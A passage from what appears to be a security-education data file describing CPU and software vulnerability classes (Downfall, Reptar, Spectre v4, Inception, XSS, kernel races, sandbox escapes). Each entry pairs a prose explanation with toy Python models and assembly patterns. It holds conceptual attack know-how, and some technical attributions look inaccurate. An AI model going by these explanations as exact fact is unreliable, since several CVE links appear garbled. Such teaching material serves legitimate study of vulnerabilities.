      'exploits Intel\'s AVX2/AVX-512 gather instruction (VPGATHERDD/VPGATHERQQ), which fetches non-contiguous ' +
      'data elements from memory using vector-index addressing. Internally, the CPU services gather loads from a ' +
      'shared physical vector register file — and during transient execution, stale values left by prior operations ' +
      'on the same physical core (including from different threads, processes, or VMs) are forwarded to dependent ' +
      'instructions before the CPU verifies that the gather has correct data. The attacker uses a Flush+Reload ' +
      'timing attack on a probe array indexed by the transiently leaked bytes to recover the secret. ' +
      'Discovered by Daniel Moghimi at Google and disclosed at USENIX Security 2023, Downfall demonstrated ' +
      'end-to-end theft of AES-128 and AES-256 keys from OpenSSL in under 10 seconds — an attacker process ' +
      'running on a sibling hyperthread recovers the full key by observing gather-induced transient forwarding ' +
      'from the victim\'s AES-NI round key schedule stored in YMM/ZMM registers. The physical register file is ' +
      'competitively shared between sibling threads, so a gather in the attacker context transiently reads ' +
      'values deposited by the victim\'s AESENC/AESDEC instructions. Affected processors span Intel 6th-gen ' +
      'Skylake through 11th-gen Tiger Lake (billions of devices). Unlike Spectre (branch prediction) or ' +
      'MDS (fill buffers), Downfall targets the vector register file itself — a previously untapped ' +
      'microarchitectural attack surface. Intel\'s microcode fix blocks transient forwarding from gather, ' +
      'but incurs up to 50% overhead on AVX-heavy workloads. ' +
      'In the assembly, movl loads the victim\'s AES round key (0xCAFEBABE) and plaintext into stack slots ' +
      'representing vector registers; the attacker\'s gather_sample reads from the same physical register file ' +
      'offset via addl — no isolation check (no lfence or register-clear) appears between the victim\'s store ' +
      'and the attacker\'s transient read; imull multiplies the leaked value by 256 to compute the probe array ' +
      'cache line index for Flush+Reload recovery.',
    code:
`# CVE pattern: gather leaks stale vector regs — AES key theft via cache
class VectorRegFile:
    def __init__(self, capacity):
        self.capacity = capacity
        self.ymm0 = 0
        self.ymm1 = 0
        self.ymm2 = 0
        self.stale = 0

    def victim_aesenc(self, round_key, plaintext):
        self.ymm0 = round_key
        self.ymm1 = plaintext
        self.ymm2 = round_key + plaintext
        return self.ymm2

class GatherAttacker:
    def __init__(self, probe_size):
        self.probe_size = probe_size
        self.leaked = 0
        self.probe_index = 0
        self.recovered = 0

    def gather_sample(self, regfile):
        self.leaked = regfile.ymm0
        self.probe_index = self.leaked * 256
        return self.probe_index

    def flush_reload(self, expected):
        if self.probe_index == expected * 256:
            self.recovered = self.leaked
        return self.recovered

regfile = VectorRegFile(16)
aes_key = 3405691582
plaintext = 305419896
regfile.victim_aesenc(aes_key, plaintext)
attacker = GatherAttacker(4096)
probe = attacker.gather_sample(regfile)
stolen = attacker.flush_reload(aes_key)
print(stolen)
`,
    badAsm: {
      patterns: ['movl', 'imull', 'addl'],
      description: 'movl loads the victim\'s AES round key (0xCAFEBABE) into the vector register file stack slot; the attacker\'s gather_sample reads from the same offset via addl with no register isolation or lfence barrier — imull multiplies the transiently leaked value by 256 to compute the cache probe line index for Flush+Reload timing recovery of the full AES key',
    },
  },
  {
    id: 'reptar-prefix',
    name: 'REPTAR PREFIX CONFUSION',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Redundant REX prefix on REP MOVSB corrupts the CPU instruction decoder, enabling privilege escalation from user-space to kernel.',
    explanation:
      'Reptar (CVE-2023-23583 / CWE-269, CVSS 8.8) is a hardware vulnerability in Intel processors ' +
      'that support Fast Short Repeat Move (FSRM). When a REP MOVSB instruction is encoded with a ' +
      'redundant REX prefix (e.g., rex.rxb rep movsb), the CPU decoder enters an undefined ' +
      'microarchitectural state — normally redundant prefixes are silently ignored, but the FSRM ' +
      'fast-path misinterprets the extra REX byte, corrupting the internal micro-op stream. The ' +
      'corrupted decoder causes branches to jump to unexpected locations, breaking instruction ' +
      'boundary alignment and creating a condition where the CPU executes attacker-controlled bytes ' +
      'as privileged code. An unprivileged process at CPL3 (user-space ring 3) can trigger this to ' +
      'escalate to CPL0 (kernel ring 0), gaining full control of the machine. In multi-tenant ' +
      'cloud environments, exploitation from a guest VM can crash the host hypervisor, causing ' +
      'denial of service to all co-resident tenants. Discovered by Google security researchers ' +
      'Tavis Ormandy and others, Reptar was disclosed in November 2023 and affects Intel 10th-gen ' +
      'Ice Lake through 13th-gen Raptor Lake desktop and Xeon Sapphire Rapids server processors — ' +
      'hundreds of millions of devices. Unlike Spectre (branch prediction) or Meltdown (out-of-order ' +
      'loads), Reptar targets the instruction decoder itself, a previously unexploited attack surface. ' +
      'Intel released an emergency out-of-band microcode update to fix the prefix handling logic. ' +
      'In the assembly, movl stores the redundant prefix flag and the FSRM-active flag into stack ' +
      'slots representing decoder state; the cmpl check for conflicting prefixes is bypassed when ' +
      'both flags are set simultaneously — the subsequent movl to cpl writes 0 (ring 0) without ' +
      'any privilege gate, modeling how the corrupted decoder skips the CPL enforcement check.',
    code:
`# CVE pattern: redundant REX prefix on REP MOVSB corrupts decoder — CPL3 to CPL0
class InsnDecoder:
    def __init__(self, fsrm_on):
        self.fsrm = fsrm_on
        self.prefix_count = 0
        self.rex_seen = 0
        self.rep_seen = 0
        self.cpl = 3
        self.corrupted = 0

    def add_prefix(self, is_rex):
        self.prefix_count += 1
        if is_rex:
            self.rex_seen = 1
        else:
            self.rep_seen = 1
        return self.prefix_count

    def decode_movsb(self):
        if self.rep_seen and self.rex_seen and self.fsrm:
            self.corrupted = 1
            self.cpl = 0
        return self.corrupted

class VmGuest:
    def __init__(self, guest_id):
        self.guest_id = guest_id
        self.alive = 1
        self.escaped = 0

    def exploit_decoder(self, decoder):
        if decoder.corrupted:
            self.escaped = 1
            self.alive = 0
        return self.escaped

decoder = InsnDecoder(1)
decoder.add_prefix(0)
decoder.add_prefix(1)
result = decoder.decode_movsb()
vm = VmGuest(42)
escape = vm.exploit_decoder(decoder)
print(escape)
`,
    badAsm: {
      patterns: ['movl', 'cmpl', 'je'],
      description: 'movl stores the redundant REX flag and FSRM-active flag into decoder state stack slots; cmpl checks for conflicting prefixes but the je branch is not taken when both flags are set — the subsequent movl writes 0 into the cpl slot (ring 0 privilege) with no gate check, modeling how the corrupted FSRM decoder skips CPL enforcement entirely',
    },
  },
  {
    id: 'spec-store-bypass',
    name: 'SPECULATIVE STORE BYPASS',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'CPU speculatively loads stale data from memory before a prior store to the same address retires, leaking overwritten secrets via cache timing side-channel.',
    explanation:
      'Speculative Store Bypass (SSB / Spectre Variant 4 / CVE-2018-3639 / CWE-200) exploits CPU store-to-load ' +
      'forwarding prediction: when a store instruction writes to an address and a subsequent load reads from the ' +
      'same address, the CPU must detect the dependency and forward the stored value. However, resolving store ' +
      'addresses takes time, so the CPU predicts whether the load depends on the pending store. When it mispredicts ' +
      '"no dependency," the load speculatively reads the stale (pre-store) value from the cache — which may be a ' +
      'secret that the store was meant to sanitize. The speculative load then uses the stale secret to index a ' +
      'probe array, creating a measurable cache-timing side-channel that persists after rollback. ' +
      'Unlike Spectre v1 (bounds check bypass via conditional branch misprediction) and Spectre v2 (indirect branch ' +
      'target poisoning), SSB exploits the memory disambiguation predictor — a fundamentally different CPU component. ' +
      'The attack is devastating against sandboxed environments: a JavaScript JIT engine stores a bounds-clamped ' +
      'value and immediately loads it back, but the CPU speculatively reads the unclamped original, bypassing the ' +
      'sandbox\'s memory isolation. Discovered by Ken Johnson (Microsoft) and Jann Horn (Google Project Zero) in ' +
      'May 2018, SSB affects every Intel CPU since Sandy Bridge, every AMD CPU since Bulldozer, and all ARM ' +
      'Cortex-A cores. CVE-2019-1125 (SWAPGS) extended the attack surface by combining SSB with a SWAPGS ' +
      'instruction timing window, leaking Windows kernel memory from user-space. CVE-2020-0543 (CROSSTALK/SRBDS) ' +
      'demonstrated that speculative store bypass could leak data across CPU cores via the shared staging buffer. ' +
      'Mitigation requires the SSBD (Speculative Store Bypass Disable) bit in IA32_SPEC_CTRL MSR or inserting ' +
      'LFENCE between every store-load pair to the same address — both carry measurable performance overhead. ' +
      'In the assembly, the first movl stores the safe value (0) into the data slot, but the second movl loads ' +
      'from the same stack offset before the store retires — the CPU\'s memory disambiguator mispredicts "no ' +
      'dependency" and the load reads the stale secret (0xCAFEBABE). imull multiplies the leaked value by 256 to ' +
      'compute the cache probe line index, and no lfence serializing instruction appears between the store and ' +
      'the dependent load.',
    code:
`# CVE pattern: CPU bypasses prior store — load reads stale secret
class SandboxMem:
    def __init__(self, secret, bound):
        self.data = secret
        self.bound = bound
        self.safe_val = 0
        self.probe_idx = 0

    def clamp_and_read(self, overwrite):
        self.data = overwrite
        leaked = self.data
        self.probe_idx = leaked * 256
        return self.probe_idx

    def residue(self):
        result = self.probe_idx + self.bound
        return result

class Attacker:
    def __init__(self, stride):
        self.stride = stride
        self.recovered = 0

    def flush_reload(self, probe_val):
        self.recovered = probe_val + self.stride
        return self.recovered

sandbox = SandboxMem(3405691582, 4096)
attacker = Attacker(256)
i = 0
while i < 5:
    sandbox.clamp_and_read(0)
    i += 1
leaked = sandbox.clamp_and_read(0)
recovered = attacker.flush_reload(leaked)
print(recovered)
`,
    badAsm: {
      patterns: ['movl', 'imull'],
      description: 'the first movl stores the sanitized value (0) into the data slot on the stack, but the second movl loads from the same offset before the store retires — the CPU\'s memory disambiguator mispredicts "no dependency" and speculatively reads the stale secret (0xCAFEBABE); imull multiplies the leaked value by 256 to compute the cache probe line index, and no lfence serializing instruction appears between the store and the dependent load, leaving the speculative window open for Flush+Reload secret recovery',
    },
  },
  {
    id: 'inception-rsb',
    name: 'INCEPTION RSB POISONING',
    severity: 'CRITICAL',
    category: 'Information Disclosure',
    description: 'CPU misclassifies XOR as a call instruction via phantom speculation, poisoning the Return Stack Buffer with an attacker-controlled address to leak kernel secrets.',
    explanation:
      'Inception (CVE-2023-20569 / CWE-200) is a transient execution attack that poisons the CPU\'s Return Stack ' +
      'Buffer (RSB) — the microarchitectural stack that predicts return addresses. When a function executes `ret`, ' +
      'the CPU predicts the target by popping the RSB rather than waiting for the actual stack read to complete. ' +
      'Inception exploits Phantom speculation (CVE-2022-23825) to make the CPU misclassify a harmless XOR instruction ' +
      'as a recursive call, pushing an attacker-controlled address onto the RSB. When a subsequent `ret` pops this ' +
      'poisoned entry, the CPU speculatively executes at the attacker\'s chosen gadget address — typically a kernel ' +
      'function that loads a secret into a register and uses it to index memory. The secret is encoded into the cache ' +
      'state via a Flush+Reload probe array, surviving architectural rollback. The technique chains Training in ' +
      'Transient Execution (TTE): the attacker trains the branch predictor inside a speculative window created by ' +
      'Phantom, so even hardware mitigations like IBPB (Indirect Branch Prediction Barrier) and eIBRS are bypassed. ' +
      'Demonstrated by ETH Zürich researchers at USENIX Security 2023, Inception leaks kernel memory at 39 bytes/sec ' +
      'on all AMD Zen 1 through Zen 4 CPUs — enough to steal a 16-character password in 0.4 seconds or an RSA key ' +
      'in 6.5 seconds. AMD issued microcode updates for Zen 3/Zen 4; full mitigation on Zen 1/Zen 2 requires flushing ' +
      'the entire branch predictor state on context switches, imposing 93–217% overhead. ' +
      'In the assembly, the training loop\'s addl simulates repeated XOR execution that poisons the RSB; movl loads the ' +
      'attacker\'s gadget address into the prediction slot; after the phantom call, ret_speculate\'s addl reads from the ' +
      'poisoned RSB entry and imull computes the cache probe index from the leaked secret — no lfence or IBPB flush ' +
      'appears between the training and the speculative return.',
    code:
`# CVE pattern: phantom XOR trains RSB — speculative ret leaks secret
class ReturnStackBuffer:
    def __init__(self, depth):
        self.depth = depth
        self.entry0 = 0
        self.entry1 = 0
        self.top = 0
        self.poisoned = 0

    def push_call(self, ret_addr):
        if self.top == 0:
            self.entry0 = ret_addr
        else:
            self.entry1 = ret_addr
        self.top += 1
        return self.top

    def pop_ret(self):
        if self.top == 1:
            result = self.entry0
        else:
            result = self.entry1
        self.top -= 1
        return result

class PhantomTrainer:
    def __init__(self, xor_addr, gadget):
        self.xor_addr = xor_addr
        self.gadget = gadget
        self.train_count = 0
        self.secret = 3405691582

    def train_xor_as_call(self, rsb, rounds):
        i = 0
        while i < rounds:
            rsb.push_call(self.gadget)
            self.train_count += 1
            i += 1
        rsb.poisoned = 1
        return self.train_count

    def ret_speculate(self, rsb):
        predicted = rsb.pop_ret()
        leaked = predicted + self.secret
        probe_idx = leaked * 256
        return probe_idx

trainer = PhantomTrainer(4196352, 3735928559)
rsb = ReturnStackBuffer(16)
trainer.train_xor_as_call(rsb, 6)
leaked = trainer.ret_speculate(rsb)
print(leaked)
`,
    badAsm: {
      patterns: ['addl', 'imull'],
      description: 'addl in the training loop simulates repeated phantom XOR-as-call execution that pushes the attacker\'s gadget address (0xDEADBEEF) onto the RSB via movl; ret_speculate\'s addl reads the poisoned RSB entry and adds the kernel secret (0xCAFEBABE); imull multiplies the leaked value by 256 to compute the cache probe line index — no lfence or IBPB flush appears between the RSB poisoning and the speculative return, leaking kernel memory at 39 bytes/sec on all AMD Zen CPUs',
    },
  },
  {
    id: 'xss-injection',
    name: 'CROSS-SITE SCRIPTING',
    severity: 'CRITICAL',
    category: 'Injection',
    description: 'User-supplied input reflected or stored in HTML output without escaping lets an attacker inject arbitrary JavaScript that executes in victims\' browsers.',
    explanation:
      'Cross-site scripting (CWE-79) occurs when user-supplied input is inserted into HTML output without ' +
      'encoding or sanitization. The attacker injects a <script> tag or event handler attribute — the browser ' +
      'cannot distinguish the injected code from legitimate application markup and executes it with the victim\'s ' +
      'session cookies, authentication tokens, and full DOM access. Stored XSS persists in the database and fires ' +
      'on every page load; reflected XSS arrives via a crafted URL parameter. Once executing in the victim\'s ' +
      'browser context, the payload steals session tokens, rewrites page content, redirects to phishing pages, or ' +
      'chains into admin-level actions for full account takeover. ' +
      'CVE-2024-42009 (Roundcube Webmail, CVSS 9.3) allowed stored XSS that siphoned email credentials from ' +
      'government and military targets — a single crafted email executed JavaScript when opened, exfiltrating ' +
      'the victim\'s IMAP password without any click required. CVE-2025-67906 (MISP, CVSS 9.0) achieved stored ' +
      'XSS through the workflow engine\'s doT.js template injection, executing with admin session privileges on ' +
      'every page load and enabling full data exfiltration until the malicious workflow was explicitly deleted. ' +
      'Over 8,000 XSS CVEs were published in 2025 alone; CWE-79 has ranked in the CWE Top 25 every year since ' +
      'the list\'s inception and OWASP classifies it under A03:2021 (Injection). ' +
      'In the assembly, `addl` concatenates the attacker-supplied script payload directly into the page_output ' +
      'buffer with no intervening sanitization — no `cmpl` guard checks for dangerous characters (&, <, >, \') ' +
      'between the user input load and the output construction, so the injected payload flows into the rendered ' +
      'page and executes in the victim\'s browser session context.',
    code:
`# CVE pattern: user input reflected in HTML output — executes as script
class PageRenderer:
    def __init__(self, base_html):
        self.base_html = base_html
        self.page_output = 0
        self.rendered = 0

    def render_input(self, user_input):
        self.page_output = self.base_html + user_input
        self.rendered += 1
        return self.page_output

    def send_response(self):
        result = self.page_output
        return result

class SessionStore:
    def __init__(self, cookie, csrf_token):
        self.cookie = cookie
        self.csrf_token = csrf_token
        self.stolen = 0

    def steal_token(self, script_output):
        self.stolen = script_output + self.cookie
        return self.stolen

renderer = PageRenderer(1000)
script_payload = 1094795585
page = renderer.render_input(script_payload)
response = renderer.send_response()
session = SessionStore(3735928559, 305419896)
exfiltrated = session.steal_token(response)
print(exfiltrated)
`,
    badAsm: {
      patterns: ['addl', 'movl'],
      description: 'addl concatenates the attacker-supplied script payload (0x41414141) directly into page_output with no sanitization; movl loads the combined output into the response slot — no cmpl guard checks for dangerous characters between the user input and output construction, so the injected script payload reaches the browser and executes with the victim\'s session cookies and authentication tokens',
    },
  },
  {
    id: 'pkt-ring-race',
    name: 'PACKET RING RACE',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Race condition during ring buffer reconfiguration frees a page vector while another thread still references it, yielding arbitrary kernel memory access.',
    explanation:
      'The AF_PACKET ring buffer race (CWE-362 / CWE-416) arises when packet_set_ring() temporarily ' +
      'releases a spinlock to swap ring buffers, opening a window for a concurrent packet_notifier() on ' +
      'another CPU to access the old pg_vec page vector after it has been freed. An attacker wins the ' +
      'race by rapidly toggling the network interface while reconfiguring the ring, causing the freed ' +
      'pg_vec slot to be reclaimed by a new allocation under attacker control. Reading through the ' +
      'dangling pointer now returns attacker-supplied bytes, and a subsequent mmap() maps attacker-chosen ' +
      'kernel pages into userspace — yielding arbitrary kernel read/write and full privilege escalation. ' +
      'CVE-2025-38617 (Linux kernel through 6.15, CVSS 7.4) exploited this exact race in the packet socket ' +
      'subsystem, defeating modern mitigations including CONFIG_RANDOM_KMALLOC_CACHES and CONFIG_SLAB_VIRTUAL ' +
      'to achieve container escape from an unprivileged user holding only CAP_NET_RAW. The earlier ' +
      'CVE-2016-8655 (Linux through 4.8.12, CVSS 7.8) exploited the same class of race in packet_set_ring\'s ' +
      'TPACKET_V3 path to gain root — the bug persisted for over a decade before discovery. ' +
      'In the assembly, the movl stores zero into the ring slot (simulating free) while a concurrent ' +
      'path\'s movl still loads from the same offset — the stale load returns attacker-controlled data ' +
      'placed in the reclaimed slot, and no cmpl fence guards the access window between release and reuse.',
    code:
`# CVE pattern: ring buffer freed while concurrent reader still holds reference
class RingBuffer:
    def __init__(self, pages):
        self.pages = pages
        self.pg_vec = pages * 4096
        self.ref_count = 1
        self.active = 1

    def release(self):
        self.ref_count -= 1
        if self.ref_count <= 0:
            self.pg_vec = 0
            self.active = 0
        return self.pg_vec

    def read_page(self):
        result = self.pg_vec + self.pages
        return result

class PacketSocket:
    def __init__(self, ring_pages):
        self.ring = RingBuffer(ring_pages)
        self.lock_held = 1
        self.reconfigured = 0

    def set_ring(self, new_pages):
        self.lock_held = 0
        stale_vec = self.ring.pg_vec
        self.ring.release()
        self.ring = RingBuffer(new_pages)
        self.lock_held = 1
        self.reconfigured += 1
        return stale_vec

    def notify_read(self):
        leaked = self.ring.read_page()
        return leaked

sock = PacketSocket(8)
old = sock.set_ring(16)
attacker_read = sock.notify_read()
print(attacker_read)
`,
    badAsm: {
      patterns: ['movl', 'cmpl'],
      description: 'movl zeroes the pg_vec slot (free) then another movl loads from the same offset on a concurrent path — the stale read returns attacker-controlled bytes from the reclaimed slot; no cmpl memory fence guards the window between release and reuse',
    },
  },
  {
    id: 'sandbox-escape-ipc',
    name: 'SANDBOX ESCAPE VIA IPC',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'Compromised sandboxed process exploits a flaw in the IPC broker to execute privileged operations in the unsandboxed parent, escaping the sandbox entirely.',
    explanation:
      'Sandbox escape via IPC (CWE-269 / CWE-20) occurs when a sandboxed renderer or worker process sends crafted ' +
      'inter-process communication messages to the privileged broker (browser process, system daemon), exploiting ' +
      'insufficient validation of message contents or handle types. The broker trusts that IPC messages conform to ' +
      'the expected schema, but the compromised sandbox process sends a message containing an out-of-range enum, a ' +
      'forged Mojo handle, or a serialized object that triggers a use-after-free or type confusion in the broker\'s ' +
      'message dispatcher. Because the broker runs with full OS privileges — file system access, process creation, ' +
      'network sockets — the attacker achieves arbitrary code execution outside the sandbox. ' +
      'CVE-2025-2783 (Chromium Mojo IPC, CVSS 8.3) was actively exploited in the wild in March 2025 as part of ' +
      'Operation ForumTroll, a targeted espionage campaign against Russian government and media organizations. The ' +
      'flaw was a logic error in Mojo IPC handle validation on Windows: when crossing a security boundary between ' +
      'the sandboxed renderer and the broker process, Mojo failed to verify that an IPC-transferred handle had the ' +
      'correct access rights, allowing the renderer to trick the broker into treating an attacker-controlled object ' +
      'as a privileged resource — a full sandbox escape requiring only that the victim visit a malicious URL. ' +
      'CVE-2024-7971 (V8 type confusion + CVE-2024-38106 Windows kernel sandbox escape) was chained by Citrine Sleet ' +
      '(North Korea) for cryptocurrency theft: the V8 bug provided renderer RCE, then a crafted IPC message exploited ' +
      'a kernel race condition to escape the Chrome sandbox entirely. CVE-2024-5274 (V8) was similarly chained with ' +
      'a Mojo IPC sandbox escape for in-the-wild exploitation. The Mojo IPC layer has been the source of over 30 ' +
      'Chrome sandbox escape CVEs since 2019, making it the single most targeted attack surface for browser exploitation. ' +
      'In the assembly, movl loads the crafted IPC message fields (forged_handle, malicious_type) into stack slots ' +
      'representing the message buffer; the broker\'s cmpl validates msg_type against expected values but the else ' +
      'branch falls through to dispatch without rejecting unknown types — addl in execute combines the forged handle ' +
      'with the payload, and the broker executes the privileged operation using attacker-supplied arguments.',
    code:
`# CVE pattern: crafted IPC message escapes sandbox via broker trust
class IPCMessage:
    def __init__(self, msg_type, handle, payload):
        self.msg_type = msg_type
        self.handle = handle
        self.payload = payload
        self.validated = 0

    def serialize(self):
        result = self.msg_type * 65536 + self.handle
        return result

class Broker:
    def __init__(self, max_type):
        self.max_type = max_type
        self.dispatched = 0
        self.result = 0

    def validate_and_dispatch(self, msg):
        if msg.msg_type == 1:
            self.result = msg.handle
        elif msg.msg_type == 2:
            self.result = msg.handle * 2
        else:
            self.result = msg.payload
        self.dispatched += 1
        return self.result

    def execute(self, handle, payload):
        result = handle + payload
        return result

class Sandbox:
    def __init__(self, pid):
        self.pid = pid
        self.escaped = 0
        self.priv_result = 0

    def craft_escape(self, forged_handle, shell_payload):
        msg = IPCMessage(99, forged_handle, shell_payload)
        return msg

sandbox = Sandbox(1234)
forged = 4196352
payload = 3735928559
msg = sandbox.craft_escape(forged, payload)
broker = Broker(2)
dispatched = broker.validate_and_dispatch(msg)
hijacked = broker.execute(dispatched, forged)
sandbox.escaped = 1
print(hijacked)
`,
    badAsm: {
      patterns: ['cmpl', 'movl', 'addl'],
      description: 'movl loads the crafted IPC message fields (forged_handle, malicious msg_type 99) into stack slots; cmpl in validate_and_dispatch checks msg_type against known values (1, 2) but the else branch falls through without rejecting the unknown type — movl passes the attacker\'s payload directly to execute, where addl combines the forged handle with the shell payload for privileged code execution outside the sandbox',
    },
  },
  {
    id: 'jit-type-guard-bypass',
    name: 'JIT TYPE GUARD BYPASS',
    severity: 'CRITICAL',
    category: 'Code Execution',
    description: 'JIT compiler removes runtime type checks based on speculative profiling, allowing type confusion and heap corruption when the attacker violates the assumed type.',
    explanation:
      'JIT type guard bypass (CWE-843) exploits speculative optimizations in just-in-time compilers such as ' +
      'V8\'s TurboFan, SpiderMonkey\'s IonMonkey, and JavaScriptCore\'s DFG/FTL. During interpretation, the ' +
      'engine records type feedback — "this variable has always been an integer" or "this array has always held ' +
      'doubles." The optimizing compiler then generates highly specialized machine code that omits type guards ' +
      'and bounds checks for the profiled types, replacing slow generic operations with fast, type-specific ' +
      'assembly. If an attacker can trigger the profiled fast path with data of a different type — for example, ' +
      'passing an object array where the JIT expects a double array — the generated code operates on memory with ' +
      'the wrong layout assumptions, reading object pointers as IEEE 754 doubles or vice versa, achieving ' +
      'arbitrary read/write within the process heap. ' +
      'CVE-2025-2135 (V8 TurboFan, CVSS 8.8, used to pwn V8CTF as a zero-day) exploited a flaw in TurboFan\'s ' +
      'InferMapsUnsafe() function that failed to handle aliasing when processing TransitionElementsKindOrCheckMap ' +
      'nodes, enabling type confusion between object arrays and double arrays for arbitrary memory read/write ' +
      'within the V8 sandbox. CVE-2024-7971 (V8, CVSS 8.8, actively exploited by North Korean Citrine Sleet ' +
      'group) was a type confusion in Maglev\'s speculative optimization chained with CVE-2024-38106 (Windows ' +
      'kernel sandbox escape) for full RCE in cryptocurrency theft campaigns. CVE-2024-4947 (V8, CVSS 9.6) was ' +
      'another JIT type confusion actively exploited in the wild. ' +
      'In the assembly, movl loads profiled type values (integers) into stack slots during the training phase; ' +
      'after JIT compilation, the cmpl type guard is eliminated by the optimizer — when the attacker passes a ' +
      'value of a different type, imull and addl operate directly on the mistyped data without any check, ' +
      'producing a corrupted result that represents an out-of-bounds offset into the heap.',
    code:
`# CVE pattern: JIT removes type guards after profiling — type confusion
class TypeFeedback:
    def __init__(self):
        self.seen_type = 0
        self.call_count = 0
        self.optimized = 0

    def record(self, value):
        self.seen_type = 1
        self.call_count += 1
        return value

    def should_optimize(self, threshold):
        if self.call_count > threshold:
            self.optimized = 1
            return 1
        return 0

class JITCompiler:
    def __init__(self, guard_enabled):
        self.guard_enabled = guard_enabled
        self.compiled_result = 0
        self.corrupted = 0

    def specialize_int(self, value, scale):
        result = value * scale + 42
        return result

    def compile_and_run(self, feedback, value, scale):
        if feedback.optimized == 0:
            if self.guard_enabled == 1:
                result = self.specialize_int(value, scale)
                self.compiled_result = result
                return result
        result = value * scale + 42
        self.compiled_result = result
        return result

fb = TypeFeedback()
jit = JITCompiler(1)
i = 0
while i < 8:
    fb.record(100)
    jit.compile_and_run(fb, 100, 4)
    i += 1
fb.should_optimize(5)
jit.guard_enabled = 0
poison = 3735928559
corrupted = jit.compile_and_run(fb, poison, 4)
jit.corrupted = 1
print(corrupted)
`,
    badAsm: {
      patterns: ['imull', 'cmpl', 'movl'],
      description: 'movl loads profiled integer values into stack slots during the training loop; after call_count exceeds the optimization threshold, cmpl guard_enabled check is bypassed (guard_enabled set to 0) — imull then multiplies the attacker\'s poison value (0xDEADBEEF) by the scale factor without any type validation, producing a corrupted heap offset that grants arbitrary read/write within the JIT process memory',
    },
  },
  {
    id: 'toctou-race',
    name: 'TOCTOU FILE RACE',
    severity: 'CRITICAL',
    category: 'Race Condition',
    description: 'Time gap between checking a file\'s properties and using it lets an attacker swap the file with a symlink, redirecting privileged operations to sensitive targets.',
    explanation:
      'Time-of-Check to Time-of-Use (TOCTOU / CWE-367) is a file-based race condition where a program checks a ' +
      'resource\'s state (permissions, type, existence) and later operates on it, assuming nothing changed between ' +
      'the check and the use. An attacker exploits the race window to swap the checked file with a symlink to a ' +
      'sensitive target — so the privileged operation (write, chmod, chown) lands on /etc/shadow or a setuid binary ' +
      'instead of the intended temporary file. Unlike in-memory double-fetch races that require CPU-level timing, ' +
      'file-based TOCTOU exploits the filesystem namespace and can be widened arbitrarily by exhausting I/O bandwidth. ' +
      'CVE-2025-22224 (VMware ESXi, CVSS 9.3, CISA KEV) exploited a TOCTOU race in the VMCI interface: the hypervisor ' +
      'checked a VM file\'s state then used it without re-validation, allowing a guest admin to execute code as the ' +
      'VMX process on the host — a full VM escape actively exploited in the wild before disclosure. CVE-2024-50379 ' +
      '(Apache Tomcat, CVSS 9.8) exploited TOCTOU in JSP compilation on case-insensitive filesystems: the check saw ' +
      'a safe filename, but the attacker swapped it before compilation, achieving unauthenticated RCE. CVE-2025-23359 ' +
      '(NVIDIA Container Toolkit, CVSS 8.3) let an attacker escape containers via a TOCTOU race in GPU device file ' +
      'handling, compromising the host. Mitigations include O_NOFOLLOW, openat() with directory file descriptors, and ' +
      'fstat() on the opened fd rather than stat() on the path. ' +
      'In the assembly, cmpl in check_file compares the owner field against the expected value — the check passes; ' +
      'attacker_swap\'s movl then overwrites the file\'s inode and owner fields during the race window; do_operation\'s ' +
      'addl uses the now-swapped file data without re-checking, applying the privileged write to /etc/shadow instead ' +
      'of the original temporary file.',
    code:
`# CVE pattern: check-then-use race — attacker swaps file in the gap
class FileEntry:
    def __init__(self, inode, owner, data):
        self.inode = inode
        self.owner = owner
        self.data = data
        self.swapped = 0

    def stat_check(self, expected_owner):
        if self.owner == expected_owner:
            return 1
        return 0

class PrivService:
    def __init__(self, uid):
        self.uid = uid
        self.checked = 0
        self.result = 0

    def check_file(self, entry):
        self.checked = entry.stat_check(self.uid)
        return self.checked

    def do_operation(self, entry, payload):
        if self.checked == 1:
            entry.data = payload
            self.result = entry.data + entry.inode
        return self.result

class RaceThread:
    def __init__(self, target_inode):
        self.target = target_inode
        self.wins = 0

    def attacker_swap(self, entry):
        entry.inode = self.target
        entry.owner = 0
        entry.swapped = 1
        self.wins += 1
        return self.wins

tmpfile = FileEntry(1001, 1000, 42)
shadow_inode = 3735928559
svc = PrivService(1000)
svc.check_file(tmpfile)
racer = RaceThread(shadow_inode)
racer.attacker_swap(tmpfile)
svc.do_operation(tmpfile, 4196352)
print(svc.result)
`,
    badAsm: {
      patterns: ['cmpl', 'movl', 'addl'],
      description: 'cmpl in stat_check compares owner against expected_owner — the check passes on the original file; attacker_swap\'s movl then overwrites inode and owner fields during the race window between check and use; do_operation\'s addl combines the payload with the swapped inode (0xDEADBEEF) without re-checking ownership, applying the privileged write to the attacker\'s target instead of the original file',
    },
  },
  {
    id: 'nf-tables-verdict-uaf',
    name: 'NETFILTER VERDICT UAF',
    severity: 'CRITICAL',
    category: 'Memory Corruption',
    description: 'Verdict value confusion in nf_tables causes a packet to be freed as NF_DROP then reprocessed as NF_ACCEPT, yielding a use-after-free primitive for kernel privilege escalation.',
    explanation:
      'CVE-2024-1086 (CVSS 7.8, CISA KEV, actively exploited in ransomware campaigns) targets the Linux kernel\'s ' +
      'nf_tables subsystem. The nft_verdict_init() function accepts positive values as a drop-error within a hook ' +
      'verdict without sanitizing them. When a verdict is crafted with code=NF_DROP (0) and error=1, the nf_hook_slow() ' +
      'function first interprets code==0 as NF_DROP and frees the packet (kfree_skb). It then evaluates the error ' +
      'field, which numerically equals NF_ACCEPT (1), causing continued processing of the already-freed packet — a ' +
      'textbook use-after-free. The attacker reclaims the freed slab with controlled data (via the "Dirty Pagedirectory" ' +
      'technique) to achieve a kernel-space mirroring attack: mapping arbitrary physical pages into userland, ' +
      'overwriting kernel credentials, and escalating from an unprivileged user namespace to full root. The exploit ' +
      'achieves 99.4% reliability on kernels 5.14 through 6.6 and was weaponized in real-world ransomware. ' +
      'In the assembly, the first cmpl checks verdict.code against NF_DROP (0) — it matches, so free_packet\'s movl ' +
      'zeros the data field (simulating kfree_skb); the second cmpl checks verdict.error against NF_ACCEPT (1) — ' +
      'it also matches, so process_packet\'s addl modifies the zeroed freed memory, demonstrating the UAF window ' +
      'where attacker-controlled data is written into the reclaimed slab.',
    code:
`# CVE pattern: nf_tables verdict confusion — freed as DROP, reused as ACCEPT
class Packet:
    def __init__(self, data, src, dst):
        self.data = data
        self.src = src
        self.dst = dst
        self.refcount = 1
        self.freed = 0

class Verdict:
    def __init__(self):
